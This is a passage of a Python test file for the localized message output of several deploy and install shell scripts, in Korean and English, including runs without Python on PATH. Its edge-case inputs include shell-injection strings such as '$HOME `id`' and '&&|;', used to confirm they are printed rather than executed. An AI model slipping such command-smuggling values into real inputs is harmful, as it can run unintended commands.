    PICK = 'case "${EFANTAS_SAY_LANG:-}" in ko|en) ;; *) case "${LC_ALL:-${LC_MESSAGES:-${LANG:-}}}" in ko|ko_*|ko.*|ko@*|korean|korean.*) EFANTAS_SAY_LANG=ko;; *) EFANTAS_SAY_LANG=en;; esac;; esac'

    def test_without_python_the_shell_prints_what_say_py_prints(self):
        """With no Python at all (a bare container before python3 is installed), msg_text reads the sentence from the language file the script
        picked: the same bytes as say.py, for every id the scripts print and in both languages, with values that need care (spaces, quotes, $,
        backslash, '=', braces, '&', an empty value and a byte that is not UTF-8). All four scripts carry the same msg_text and the same pick of
        the scripts' language (EFANTAS_SAY_LANG, else Korean for a Korean locale and English otherwise)."""
        import os
        import re
        import subprocess
        root = Path(i18n.__file__).resolve().parents[3]
        ko = i18n.catalog(i18n.DEFAULT)["messages"]
        bodies, ids = set(), {}
        for rel in self.SCRIPTS:
            text = (root / rel).read_text(encoding="utf-8")
            body = re.search(r"^msg_text\(\) \{\n.*?^\}\n", text, re.S | re.M)
            self.assertTrue(body, f"{rel} has no msg_text")
            bodies.add(body.group(0))
            self.assertIn("\n" + self.PICK + "\nexport EFANTAS_SAY_LANG\n", text, f"{rel}: the scripts' language pick")
            self.assertRegex(text, r'(?m)^SAY_LANG=.*/i18n/\$EFANTAS_SAY_LANG\.json"', f"{rel}: msg_text must read the picked language file")
            for _, mid, _ in self.shell_calls(text):
                ids[mid] = rel
        self.assertEqual(len(bodies), 1, "the four scripts carry different msg_text functions")
        for mid in ids:                                               # what msg_text can read: one line, no JSON escape
            self.assertIsNone(re.search(r'[\\"\x00-\x1f]', ko[mid]), f"{mid}: msg_text cannot print a sentence with \\, \" or a control character")
        tricky = [b"a b", b'x"y', b"x'y", b"$HOME `id`", b"a\\b\\n", b"k=v=w", b"{other}", b"&&|;", b"", b"\xff\xfe raw", KO["InstallScriptSentences.test_without_python_the_shell_prints_what_say_py_prints.1"].encode()]
        body = bodies.pop()
        env = {"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "LANG": "C"}
        en = i18n.catalog("en")["messages"]
        for mid in ids:
            self.assertIsNone(re.search(r'[\\"\x00-\x1f]', en[mid]), f"{mid}: msg_text cannot print an English sentence with \\, \" or a control character")
        checked = 0
        for lang in ("ko", "en"):
            bash = ["bash", "-c", 'SAY_LANG=$1; shift; eval "$1"; shift; msg_text "$@"', "bash", str(root / "deploy/pc_tools/i18n" / f"{lang}.json"), body]
            for n, mid in enumerate(sorted(ids)):
                names = sorted(set(i18n._PLACE.findall(ko[mid])))
                vals = {name: tricky[(n + k) % len(tricky)] for k, name in enumerate(names)}
                args = [b"%s=%s" % (k.encode(), v) for k, v in vals.items()] + [b"unused=1"]
                msg = i18n.Msg(mid)
                msg.params = {k: v.decode("utf-8", "surrogateescape") for k, v in vals.items()}
                want = msg.text(lang).encode("utf-8", "surrogateescape") + b"\n"
                got = subprocess.run([a.encode() if isinstance(a, str) else a for a in bash] + [mid.encode()] + args, capture_output=True, env=env, timeout=20)
                self.assertEqual(got.stdout, want, f"{lang} {mid}")
                checked += 1
        self.assertGreater(checked, 180)
        msg = i18n.Msg("install_pc.repo_not_found")
        msg.params = {"repo": b"\xff\xfe /r e".decode("utf-8", "surrogateescape")}
        for extra, lang in (({}, "en"), ({"LANG": "C.UTF-8"}, "en"), ({"LANG": "en_US.UTF-8"}, "en"), ({"LANG": "ko_KR.UTF-8"}, "ko"),
                            ({"LC_ALL": "ko_KR.UTF-8", "LANG": "en_US.UTF-8"}, "ko"), ({"LC_MESSAGES": "en_US.UTF-8", "LANG": "ko_KR.UTF-8"}, "en"),
                            ({"EFANTAS_SAY_LANG": "ko"}, "ko"), ({"EFANTAS_SAY_LANG": "en", "LANG": "ko_KR.UTF-8"}, "en"),
                            ({"EFANTAS_SAY_LANG": "fr", "LANG": "ko_KR.UTF-8"}, "ko"), ({"LANG": "ko"}, "ko"), ({"LANG": "korean"}, "ko"),
                            ({"LANG": "kok_IN.UTF-8"}, "en"), ({"LANG": "KO_KR.UTF-8"}, "en")):
            with self.subTest(environment=extra):            # say.py itself: the same bytes for a raw byte, in the scripts' language
                say = subprocess.run([sys.executable, "-B", str(root / "deploy/pc_tools/say.py"), b"install_pc.repo_not_found", b"repo=\xff\xfe /r e"],
                                     capture_output=True, env={"PATH": env["PATH"], **extra}, timeout=30)
                self.assertEqual(say.stdout, msg.text(lang).encode("utf-8", "surrogateescape") + b"\n")
        bash = ["bash", "-c", 'SAY_LANG=$1; shift; eval "$1"; shift; msg_text "$@"', "bash", str(root / "deploy/pc_tools/i18n" / f"{i18n.DEFAULT}.json"), body]
        miss = subprocess.run([a.encode() if isinstance(a, str) else a for a in bash] + [b"install_ocr.ready"], capture_output=True, env=env, timeout=20)
        self.assertIn(b"{", miss.stdout)                              # a placeholder without a value stays as it is, as with say.py
        none = subprocess.run([a.encode() if isinstance(a, str) else a for a in bash] + [b"install_ocr.no_such_id"], capture_output=True, env=env, timeout=20)
        self.assertEqual((none.returncode, none.stdout), (1, b""))   # unknown id: msg falls back to printing the id and the values

    def test_each_script_runs_its_own_msg_without_python(self):
        """Each script's own prologue (everything before its argument loop, plus its say()), run from the script's real place with no Python on
        PATH (a bare container): msg / say print the sentence from the language file the script names — not the raw id. This covers each
        script's msg() choice and its SAY_LANG path, which the msg_text comparison above does not see."""
        import re
        import shutil
        import subprocess
        root = Path(i18n.__file__).resolve().parents[3]
        cases = {"deploy/install_pc.sh": ("say", "install_pc.repo_not_found", {"repo": "/r e/x"}, "[install_pc] "),
                 "deploy/pc_tools/provision_jetson.sh": ("msg", "provision_jetson.repo_not_found", {"path": "/p q"}, ""),
                 "deploy/pc_tools/install_ops_service.sh": ("msg", "install_ops_service.repo_not_found", {"repo": "/r"}, ""),
                 "deploy/pc_tools/install_ocr.sh": ("say", "install_ocr.ready", {"dir": "/m"}, "[install_ocr] ")}
        self.assertEqual(set(cases), set(self.SCRIPTS))
        with tempfile.TemporaryDirectory() as d:
            nopy = Path(d) / "bin"
            nopy.mkdir()
            for tool in ("bash", "grep", "dirname", "readlink", "sed", "cat"):  # what the prologues and msg_text use — and no python
                found = shutil.which(tool)
                if found:
                    (nopy / tool).symlink_to(found)
            env = {"PATH": str(nopy), "HOME": d, "LANG": "C.UTF-8"}
            self.assertNotEqual(subprocess.run([str(nopy / "bash"), "-c", "command -v python3 || command -v python"], env=env, capture_output=True).returncode, 0)
            languages = (({"LANG": "C.UTF-8"}, "en"), ({"LANG": "en_US.UTF-8"}, "en"), ({"LANG": "ko_KR.UTF-8"}, "ko"), ({}, "en"),
                         ({"LANG": "C.UTF-8", "EFANTAS_SAY_LANG": "ko"}, "ko"), ({"LANG": "ko_KR.UTF-8", "EFANTAS_SAY_LANG": "en"}, "en"),
                         ({"LANG": "ko_KR.UTF-8", "EFANTAS_SAY_LANG": "ja"}, "ko"), ({"LANG": "kok_IN.UTF-8"}, "en"), ({"LANG": "korean"}, "ko"),
                         ({"LANG": "KO_KR.UTF-8"}, "en"), ({"LC_ALL": "ko_KR.UTF-8", "LANG": "en_US.UTF-8"}, "ko"))
            for rel, (fn, mid, vals, prefix) in cases.items():
                for extra, lang in languages:
                    with self.subTest(script=rel, environment=extra):
                        lines = (root / rel).read_text(encoding="utf-8").split("\n")
                        loop = next(i for i, ln in enumerate(lines) if re.match(r"while \[ \$# -gt 0 \]; do", ln))
                        say_def = next((ln for ln in lines if ln.startswith("say() {")), "")
                        call = " ".join([fn, mid] + [f"{k}='{v}'" for k, v in vals.items()])
                        script = "\n".join(lines[:loop] + [say_def, call, '[ -f "$SAY_LANG" ] && echo LANGUAGE_FILE_FOUND', 'echo "picked=$EFANTAS_SAY_LANG"'])
                        out = subprocess.run([str(nopy / "bash"), "-c", script, str(root / rel)], env={"PATH": str(nopy), "HOME": d, **extra},
                                             capture_output=True, timeout=30)
                        want = prefix + i18n.t(mid, lang=lang, **vals) + f"\nLANGUAGE_FILE_FOUND\npicked={lang}\n"
                        self.assertEqual(out.stdout.decode("utf-8", "replace"), want, out.stderr.decode("utf-8", "replace")[-300:])

    def test_embedded_python_speaks_the_scripts_language(self):
        """The scripts' embedded Python renders every sentence with lang=L, L being the scripts' pick (EFANTAS_SAY_LANG), never the
        server's own language: on an English system its lines would otherwise come out Korean between English ones."""
        import ast
        import re
        root = Path(i18n.__file__).resolve().parents[3]
        seen = 0
        for rel in self.SCRIPTS:
            text = (root / rel).read_text(encoding="utf-8")
            for m in re.finditer(r"i18n\.t\(", text):
                depth, j = 1, m.end()
                while j < len(text) and depth:
                    depth += {"(": 1, ")": -1}.get(text[j], 0)
                    j += 1
                call = ast.parse("f" + text[m.end() - 1:j], mode="eval").body
                line = text.count("\n", 0, m.start()) + 1
                lang = next((k.value for k in call.keywords if k.arg == "lang"), None)
                self.assertTrue(isinstance(lang, ast.Name) and lang.id == "L", f"{rel}:{line} renders without the scripts' language")
                seen += 1
            blocks = re.findall(r"(?s)(?:<<'(?:EOF|PYEOF)'[^\n]*\n.*?\n(?:EOF|PYEOF)\n|-c '[^']*')", text)
            covered = 0
            for block in blocks:
                if "i18n.t(" in block:
                    self.assertIn('L = os.environ.get("EFANTAS_SAY_LANG")', block, f"{rel}: a block uses L without picking it")
                    covered += block.count("i18n.t(")
            self.assertEqual(covered, text.count("i18n.t("), f"{rel}: an i18n.t call sits outside the blocks this test reads")
        self.assertGreater(seen, 15)

    def test_provision_result_lines_follow_the_scripts_language(self):
        """provision_jetson.sh's result block, run as the script runs it, in both languages."""
        import json as _json
        import os
        import re
        import subprocess
        root = Path(i18n.__file__).resolve().parents[3]
        text = (root / "deploy/pc_tools/provision_jetson.sh").read_text(encoding="utf-8")
        body = re.search(r"(?s)<<'PYEOF'\n(.*?)\nPYEOF\n", text).group(1)
        report = _json.dumps({"host": "dev@192.0.2.1", "dir": "/r", "engines": 0, "ready": True, "required_failed": 0, "warnings": 1,
                              "checks": [{"status": "warn", "item": "disk", "detail": "low"}]})
        for lang in ("en", "ko"):
            with self.subTest(lang=lang):
                out = subprocess.run([sys.executable, "-B", "-c", body, report, "dev@192.0.2.1", str(root / "deploy/pc_tools")],
                                     env={**os.environ, "EFANTAS_SAY_LANG": lang}, capture_output=True, text=True, timeout=60)
                self.assertEqual(out.returncode, 0, out.stderr[-500:])
                lines = out.stdout.splitlines()
                self.assertEqual(lines[0], i18n.t("provision_jetson.device_line", lang=lang, host="dev@192.0.2.1", dir="/r", engines="0"))
                self.assertIn(i18n.t("provision_jetson.check_warn", lang=lang, item="disk", detail="low"), lines)
                self.assertIn(i18n.t("provision_jetson.next", lang=lang) + "\n", out.stdout)        # this sentence starts with a blank line
                self.assertIn(i18n.t("provision_jetson.next_service", lang=lang) + "\n", out.stdout)

    def test_the_reader_catches_a_typo_and_a_missing_value(self):
        sample = ('say install_ocr.redy dir="$D"\ntodo+=("$(msg install_pc.todo_lang)")\nmsg install_pc.plan venv="$V" app="${A:-$(msg install_pc.plan_none)}" x=1\n'
                  'say install_pc.venv_reused venv="$V" \\\n  version="$X"\n')
        calls = {(mid, frozenset(n)) for _, mid, n in self.shell_calls(sample)}
        self.assertIn(("install_ocr.redy", frozenset({"dir"})), calls)
        self.assertIn(("install_pc.todo_lang", frozenset()), calls)       # no value — the real call gives retry=…, so this would be reported
        self.assertIn(("install_pc.plan_none", frozenset()), calls)      # the inner call ends at its own ')'
        self.assertIn(("install_pc.plan", frozenset({"venv", "app", "x"})), calls)
        self.assertIn(("install_pc.venv_reused", frozenset({"venv", "version"})), calls)   # a value on the continued line belongs to the same call
        py = 'print(i18n.t("provision_jetson.ready_line", ready=i18n.t("provision_jetson.yes") if r else i18n.t("provision_jetson.no"),\n      engines=str(e)))'
        self.assertEqual({(mid, frozenset(n)) for _, mid, n in self.python_calls(py)},
                         {("provision_jetson.ready_line", frozenset({"ready", "engines"})), ("provision_jetson.yes", frozenset()), ("provision_jetson.no", frozenset())})


class InstallScriptHelp(unittest.TestCase):
    """install_pc.sh --help prints its whole leading comment block, not a fixed line range that would cut a longer header's last line,
    the prerequisites (Quick start step 2 tells readers to run --help first)."""

    def test_install_pc_help_prints_the_whole_header(self):
        import subprocess
        root = Path(i18n.__file__).resolve().parents[3]
        script = root / "deploy" / "install_pc.sh"
        lines = script.read_text(encoding="utf-8").splitlines()
        header = []
        for line in lines[1:]:
            if not line.startswith("#"):
                break
            header.append(line)
        with tempfile.TemporaryDirectory() as home:
            r = subprocess.run(["bash", str(script), "--help"], capture_output=True, text=True, timeout=60,
                               env={"PATH": "/usr/bin:/bin", "HOME": home, "LANG": "C.UTF-8"})
            self.assertEqual(os.listdir(home), [])                    # --help creates nothing
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout.splitlines(), header)
        self.assertTrue(header[-1].startswith("#  Prerequisites:"), header[-1])


if __name__ == "__main__":
    unittest.main(verbosity=1)
